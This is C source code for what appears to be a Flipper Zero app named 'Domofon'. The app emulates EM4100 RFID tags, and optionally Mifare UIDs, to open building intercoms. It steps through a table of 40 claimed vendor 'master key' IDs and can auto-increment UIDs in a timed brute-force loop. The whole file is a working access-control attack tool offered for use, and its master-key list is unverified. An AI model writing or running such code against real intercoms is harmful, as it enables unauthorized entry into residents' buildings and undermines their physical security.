/* Domofon - intercom master keys and automatic UID brute force.
 * RFID: EM4100, one DMA entry per half period (31 ticks, pulse 16 on high).
 * NFC : Mifare UID, ATQA 0x0004, SAK 0x08 - disabled by default.
 * After a successful build set USE_NFC to 1 to enable NFC.
 *
 * NOTE: furi_hal_rfid_init() is intentionally NOT called here.
 * In official firmware this symbol is disabled for external apps
 * (see targets/f7/api_symbols.csv: "Function,-,furi_hal_rfid_init").
 * The RFID HAL is already initialized by the firmware itself at boot
 * (targets/f7/src/main.c -> furi_hal_init -> furi_hal_rfid_init),
 * and calling init a second time would hit
 * furi_check(furi_hal_rfid == NULL) and crash the device.
 */

#include <furi.h>
#include <furi_hal.h>
#include <furi_hal_rfid.h>
#include <gui/gui.h>
#include <notification/notification.h>
#include <notification/notification_messages.h>
#include <stdio.h>
#include <string.h>

#define USE_NFC 0

#if USE_NFC
#include <furi_hal_nfc.h>
#ifdef FURI_HAL_NFC_CARRIER_HZ
#define NFC_NEW 1
#endif
#endif

#define KEYS  40
#define BITS  64
#define PER   (BITS * 2)
#define SPEEDS 4

typedef enum { ScMenu, ScRfid, ScNfc } Screen;
typedef enum { KKeys, KBrute } Kind;

typedef struct {
    const char* name;
    uint8_t id[5];
} Key;

static const Key keys[KEYS] = {
    {"Metakom",       {0x01, 0, 0, 0, 0}},
    {"Metakom 2",     {0x00, 0, 0, 0, 0x01}},
    {"Metakom-M",     {0x0E, 0, 0, 0, 0}},
    {"Metakom-S",     {0x01, 0, 0, 0, 0x01}},
    {"Tagan",         {0x02, 0, 0, 0, 0}},
    {"Tagan 2",       {0x02, 0, 0, 0, 0x01}},
    {"Factorial",     {0x03, 0, 0, 0, 0}},
    {"Factorial 2",   {0x03, 0, 0, 0, 0x01}},
    {"StroyMaster",   {0x04, 0, 0, 0, 0}},
    {"Key-Service",   {0x05, 0, 0, 0, 0}},
    {"Key-Service 2", {0x05, 0, 0, 0, 0x01}},
    {"Elite",         {0x06, 0, 0, 0, 0}},
    {"Real",          {0x07, 0, 0, 0, 0}},
    {"Cyfral",        {0x08, 0, 0, 0, 0}},
    {"Cyfral 2",      {0x08, 0, 0, 0, 0x01}},
    {"Comax",         {0x09, 0, 0, 0, 0}},
    {"Vizit",         {0x0A, 0, 0, 0, 0}},
    {"Vizit 2",       {0x0A, 0, 0, 0, 0x01}},
    {"Tekom",         {0x0B, 0, 0, 0, 0}},
    {"Solo",          {0x0C, 0, 0, 0, 0}},
    {"Rainmann",      {0x0D, 0, 0, 0, 0}},
    {"Rainmann 2",    {0x0D, 0, 0, 0, 0x01}},
    {"Service 0F",    {0x0F, 0, 0, 0, 0}},
    {"Service 10",    {0x10, 0, 0, 0, 0}},
    {"Service 20",    {0x20, 0, 0, 0, 0}},
    {"Barrier",       {0x30, 0, 0, 0, 0}},
    {"Blokpost",      {0x31, 0, 0, 0, 0}},
    {"Raduga",        {0x32, 0, 0, 0, 0}},
    {"Pulsar",        {0x33, 0, 0, 0, 0}},
    {"Neva",          {0x34, 0, 0, 0, 0}},
    {"Baikal",        {0x35, 0, 0, 0, 0}},
    {"Elektron",      {0x36, 0, 0, 0, 0}},
    {"SKUD",          {0x37, 0, 0, 0, 0}},
    {"Gamma",         {0x38, 0, 0, 0, 0}},
    {"All zero",      {0x00, 0, 0, 0, 0}},
    {"All FF",        {0xFF, 0xFF, 0xFF, 0xFF, 0xFF}},
    {"Pattern 1",     {0x01, 0x02, 0x03, 0x04, 0x05}},
    {"Pattern 2",     {0x0A, 0x0B, 0x0C, 0x0D, 0x0E}},
    {"Pattern 3",     {0xA0, 0xA1, 0xA2, 0xA3, 0xA4}},
    {"Pattern 4",     {0xFE, 0xED, 0xFA, 0xCE, 0x01}},
};

static const char* spd_lbl[SPEEDS] = {"SLOW", "NORM", "FAST", "TURBO"};
static const uint16_t spd_ms[SPEEDS] = {500, 300, 180, 110};

typedef struct {
    Gui* gui;
    ViewPort* vp;
    FuriMutex* mtx;
    NotificationApp* nt;
    FuriThread* th;
    volatile bool run;
    volatile bool quit;
    Screen sc;
    uint8_t cur;
    uint8_t idx;
    Kind kind;
    bool auto_step;
    uint8_t spd;
    uint32_t cnt;
    uint8_t id[5];
    uint8_t uid[4];
    uint32_t dur[PER];
    uint32_t pulse[PER];
} App;

/* ---------- EM4100 ---------- */

static uint64_t enc(const uint8_t* id) {
    uint64_t f = 0;

    for(uint8_t i = 0; i < 9; i++) f = (f << 1) | 1;

    for(uint8_t b = 0; b < 5; b++) {
        for(uint8_t h = 0; h < 2; h++) {
            uint8_t n = h ? (uint8_t)(id[b] & 15) : (uint8_t)(id[b] >> 4);
            uint8_t o = 0;

            for(uint8_t k = 0; k < 4; k++) {
                uint8_t bit = (n >> (3 - k)) & 1;
                o += bit;
                f = (f << 1) | bit;
            }
            f = (f << 1) | (o & 1);
        }
    }

    for(uint8_t c = 0; c < 4; c++) {
        uint8_t o = 0;
        for(uint8_t r = 0; r < 10; r++) o += (f >> (58 - r * 5 - c)) & 1;
        f = (f << 1) | (o & 1);
    }

    return f << 1;
}

static void em_build(App* a) {
    uint64_t f = enc(a->id);

    for(uint8_t b = 0; b < BITS; b++) {
        for(uint8_t h = 0; h < 2; h++) {
            uint8_t i = b * 2 + h;
            a->dur[i] = 31;
            a->pulse[i] = (((f >> (63 - b)) & 1) != h) ? 16 : 0;
        }
    }
}

static void rfid_cb(bool half, void* ctx) {
    UNUSED(half);
    UNUSED(ctx);
}

static void rfid_apply(App* a) {
    furi_hal_rfid_tim_emulate_dma_stop();
    em_build(a);
    furi_hal_rfid_tim_emulate_dma_start(a->dur, a->pulse, PER, rfid_cb, a);
}

/* ---------- NFC ---------- */

#if USE_NFC
static void nfc_apply(App* a) {
#ifdef NFC_NEW
    static uint8_t atqa[2] = {0x04, 0x00};
    furi_hal_nfc_iso14443a_listener_set_col_res_data(a->uid, 4, atqa, 0x08);
    furi_hal_nfc_listener_idle();
    furi_hal_nfc_listener_enable_rx();
#else
    FuriHalNfcDevData d;
    memset(&d, 0, sizeof(d));
    d.uid_len = 4;
    memcpy(d.uid, a->uid, 4);
    d.atqa[0] = 0x04;
    d.sak = 0x08;
    furi_hal_nfc_listen_stop();
    furi_hal_nfc_listen_start(&d);
#endif
}
#endif

/* ---------- stepping ---------- */

static void step(App* a) {
    if(a->sc == ScRfid) {
        if(a->kind == KKeys) {
            a->idx = (a->idx + 1) % KEYS;
            memcpy(a->id, keys[a->idx].id, 5);
        } else {
            for(int8_t i = 4; i >= 0; i--)
                if(++a->id[i]) break;
        }
        rfid_apply(a);
    }
#if USE_NFC
    else {
        if(a->kind == KKeys) {
            a->idx = (a->idx + 1) % KEYS;
            memcpy(a->uid, keys[a->idx].id, 4);
        } else {
            for(int8_t i = 3; i >= 0; i--)
                if(++a->uid[i]) break;
        }
        nfc_apply(a);
    }
#endif
    a->cnt++;
}

static int32_t worker(void* ctx) {
    App* a = ctx;

    /* No furi_hal_rfid_init() here: the firmware already initialized
     * the RFID HAL at boot, and the symbol is disabled for external apps. */

    if(a->sc == ScRfid) {
        rfid_apply(a);
    }
#if USE_NFC
    else {
#ifdef NFC_NEW
        furi_hal_nfc_acquire();
        furi_hal_nfc_set_mode(FuriHalNfcModeListener, FuriHalNfcTechIso14443a);
#else
        furi_hal_nfc_init();
#endif
        nfc_apply(a);
    }
#endif

    furi_delay_ms(300);

    while(a->run) {
        uint32_t w = 50;

        if(a->auto_step) {
            w = spd_ms[a->spd] + ((a->sc == ScRfid) ? 0 : 250);
            step(a);
            view_port_update(a->vp);
        }
        furi_thread_flags_wait(1, FuriFlagWaitAny, w);
    }

    if(a->sc == ScRfid) {
        furi_hal_rfid_tim_emulate_dma_stop();
        furi_hal_rfid_pins_reset();
    }
#if USE_NFC
    else {
#ifdef NFC_NEW
        furi_hal_nfc_listener_sleep();
        furi_hal_nfc_release();
#else
        furi_hal_nfc_listen_stop();
        furi_hal_nfc_sleep();
#endif
    }
#endif
    return 0;
}

/* ---------- ui ---------- */

static void draw(Canvas* c, void* ctx) {
    App* a = ctx;
    char s[24];
    bool rfid = (a->sc == ScRfid);

    furi_mutex_acquire(a->mtx, FuriWaitForever);

    canvas_set_color(c, ColorWhite);
    canvas_draw_box(c, 0, 0, 128, 64);
    canvas_set_color(c, ColorBlack);
    canvas_draw_box(c, 0, 0, 128, 12);
    canvas_set_color(c, ColorWhite);
    canvas_set_font(c, FontSecondary);
    canvas_draw_str(c, 3, 10, "DOMOFON");

    if(a->sc == ScMenu) {
        const char* it[4] = {"RFID keys", "RFID brute", "NFC keys", "NFC brute"};

        for(uint8_t i = 0; i < 4; i++) {
            uint8_t y = 24 + i * 10;

            if(i == a->cur) {
                canvas_draw_box(c, 2, y - 8, 124, 10);
                canvas_set_color(c, ColorWhite);
                canvas_draw_str(c, 6, y, it[i]);
                canvas_set_color(c, ColorBlack);
            } else {
                canvas_draw_str(c, 6, y, it[i]);
            }
        }
#if !USE_NFC
        canvas_draw_str_aligned(c, 64, 62, AlignCenter, AlignBottom, "NFC off");
#else
        canvas_draw_str_aligned(c, 125, 62, AlignRight, AlignBottom, "OK >");
#endif
        furi_mutex_release(a->mtx);
        return;
    }

    canvas_set_color(c, ColorBlack);
    canvas_draw_str(c, 3, 23, (a->kind == KKeys) ? keys[a->idx].name : "brute");
    canvas_draw_str_aligned(c, 125, 23, AlignRight, AlignBottom, spd_lbl[a->spd]);

    canvas_set_font(c, FontPrimary);
    if(rfid) {
        snprintf(s, sizeof(s), "%02X%02X%02X%02X%02X", a->id[0], a->id[1], a->id[2], a->id[3], a->id[4]);
    } else {
        snprintf(s, sizeof(s), "%02X%02X%02X%02X", a->uid[0], a->uid[1], a->uid[2], a->uid[3]);
    }
    canvas_draw_str_aligned(c, 64, 38, AlignCenter, AlignBottom, s);

    uint8_t pct = (a->kind == KBrute) ? (rfid ? a->id[4] : a->uid[3])
                                      : (uint8_t)((a->idx * 255) / (KEYS - 1));
    canvas_draw_frame(c, 3, 42, 122, 6);
    if(pct) canvas_draw_box(c, 4, 43, (uint8_t)((120 * pct) / 255), 4);

    canvas_set_font(c, FontSecondary);
    snprintf(s, sizeof(s), "try %lu", (unsigned long)a->cnt);
    canvas_draw_str(c, 3, 56, s);
    canvas_draw_str(c, 3, 62, a->auto_step ? "OK hold" : "OK go");
    canvas_draw_str_aligned(c, 125, 62, AlignRight, AlignBottom, "BACK");

    furi_mutex_release(a->mtx);
}

/* ---------- control ---------- */

static void stop_emul(App* a) {
    if(!a->run) return;
    a->run = false;
    furi_thread_flags_set(furi_thread_get_id(a->th), 1);
    furi_thread_join(a->th);
    furi_thread_free(a->th);
    a->th = NULL;
    notification_message(a->nt, &sequence_blink_stop);
}

static void start_emul(App* a) {
    a->cnt = 0;
    a->idx = 0;
    a->auto_step = true;

    if(a->kind == KKeys) {
        memcpy(a->id, keys[0].id, 5);
        memcpy(a->uid, keys[0].id, 4);
    } else {
        memset(a->id, 0, 5);
        memset(a->uid, 0, 4);
    }

    a->run = true;
    a->th = furi_thread_alloc_ex("DomofonEmul", 2048, worker, a);
    furi_thread_start(a->th);
    notification_message(a->nt, &sequence_blink_start_blue);
}

static void input(InputEvent* e, void* ctx) {
    App* a = ctx;

    if(e->type != InputTypeShort && e->type != InputTypeRepeat) return;
    furi_mutex_acquire(a->mtx, FuriWaitForever);

    if(a->sc == ScMenu) {
        if(e->key == InputKeyUp) {
            a->cur = (a->cur + 3) % 4;
        } else if(e->key == InputKeyDown) {
            a->cur = (a->cur + 1) % 4;
        } else if(e->key == InputKeyOk) {
            a->kind = (a->cur % 2) ? KBrute : KKeys;
            a->sc = (a->cur < 2) ? ScRfid : ScNfc;
            furi_mutex_release(a->mtx);
            start_emul(a);
            view_port_update(a->vp);
            return;
        } else if(e->key == InputKeyBack) {
            a->quit = true;
        }
    } else if(e->key == InputKeyBack) {
        furi_mutex_release(a->mtx);
        stop_emul(a);
        a->sc = ScMenu;
        view_port_update(a->vp);
        return;
    } else if(e->key == InputKeyOk) {
        a->auto_step = !a->auto_step;
        if(!a->auto_step) step(a);
    } else if(e->key == InputKeyUp) {
        a->spd = (a->spd + 1) % SPEEDS;
    } else if(e->key == InputKeyDown) {
        a->spd = (a->spd + SPEEDS - 1) % SPEEDS;
    }

    furi_mutex_release(a->mtx);
    view_port_update(a->vp);
}

/* ---------- entry ---------- */

int32_t domofon_app(void* p) {
    App* a;
    UNUSED(p);

    a = malloc(sizeof(App));
    if(!a) return -1;
    memset(a, 0, sizeof(App));

    a->mtx = furi_mutex_alloc(FuriMutexTypeNormal);
    a->nt = furi_record_open(RECORD_NOTIFICATION);
    a->sc = ScMenu;
    a->spd = 2;

    a->vp = view_port_alloc();
    view_port_draw_callback_set(a->vp, draw, a);
    view_port_input_callback_set(a->vp, input, a);

    a->gui = furi_record_open(RECORD_GUI);
    gui_add_view_port(a->gui, a->vp, GuiLayerFullscreen);

    while(!a->quit) furi_delay_ms(50);

    stop_emul(a);
    gui_remove_view_port(a->gui, a->vp);
    view_port_free(a->vp);
    furi_record_close(RECORD_GUI);
    furi_record_close(RECORD_NOTIFICATION);
    furi_mutex_free(a->mtx);
    free(a);
    return 0;
}
